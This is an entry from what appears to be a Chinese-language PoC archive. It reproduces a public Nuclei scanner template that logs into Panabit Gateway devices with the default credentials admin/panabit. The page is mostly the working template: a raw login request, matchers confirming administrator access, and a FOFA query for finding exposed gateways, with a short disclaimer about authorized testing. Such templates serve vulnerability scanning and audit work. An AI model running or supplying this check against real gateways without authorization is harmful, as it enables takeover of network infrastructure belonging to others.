---
title: 'panabit-default-login: Panabit Gateway - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/panabit/panabit-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BI5Gg8vWIHGZgiN3yWR--N2WYlNDEZg9HyJxrio_1g7XyOXmHnvoG4JBkBPRMULHna7yXqtmcOOLgfJLN_w_wT22vVo
references:
- https://s4e.io/tools/panabit-gateway-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=b6f4a695d2b828af45a58ce3e5b075e54b30e042+34
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/panabit-default-login.yaml
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://bbs.panabit.com/
- https://www.panabit.com/
- https://tht1013.wordpress.com/2012/05/10/panabit%E5%AE%89%E8%A3%9D%E6%8C%87%E5%8D%97/
---

# panabit-default-login: Panabit Gateway - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BI5Gg8vWIHGZgiN3yWR--N2WYlNDEZg9HyJxrio_1g7XyOXmHnvoG4JBkBPRMULHna7yXqtmcOOLgfJLN_w_wT22vVo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Panabit Gateway default credentials were discovered.

## PoC

```yaml
id: panabit-default-login

info:
  name: Panabit Gateway - Default Login
  author: pikpikcu,ritikchaddha
  severity: critical
  description: Panabit Gateway default credentials were discovered.
  reference:
    - https://max.book118.com/html/2017/0623/117514590.shtm
    - https://en.panabit.com/wp-content/uploads/Panabit-Intelligent-Application-Gateway-04072020.pdf
    - https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-1391
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="Panabit-智能网关"
  tags: panabit,default-login,intrusive,vuln

http:
  - raw:
      - |
        POST /login/userverify.cgi HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAjZMsILtbrBp8VbC
        Referer: {{BaseURL}}/login/login.htm
        Accept-Encoding: gzip, deflate
        Accept-Language: en-GB,en-US;q=0.9,en;q=0.8

        ------WebKitFormBoundaryAjZMsILtbrBp8VbC
        Content-Disposition: form-data; name="username"

        {{username}}
        ------WebKitFormBoundaryAjZMsILtbrBp8VbC
        Content-Disposition: form-data; name="password"

        {{password}}
        ------WebKitFormBoundaryAjZMsILtbrBp8VbC--

    payloads:
      username:
        - admin
      password:
        - panabit
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<META HTTP-EQUIV=REFRESH CONTENT="0;URL=/index.htm">'
          - 'urn:schemas-microsoft-com:vml'
        condition: and

      - type: word
        part: header
        words:
          - "paonline_admin"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022025ebcaba4d93fe7c9d8c6816e5adc936af3a345b881479ce7a902d7fbe189275022100894f0b42f47b8e7d40e47d4838903e18b216033f42abc41505ff96bcfe7d274b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_panabit-default-login-panabit-gateway-default-login.yaml`](../../pocs/2025/2025_panabit-default-login-panabit-gateway-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/panabit/panabit-default-login.yaml
- https://s4e.io/tools/panabit-gateway-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=b6f4a695d2b828af45a58ce3e5b075e54b30e042+34
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/panabit-default-login.yaml
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://bbs.panabit.com/
- https://www.panabit.com/
- https://tht1013.wordpress.com/2012/05/10/panabit%E5%AE%89%E8%A3%9D%E6%8C%87%E5%8D%97/
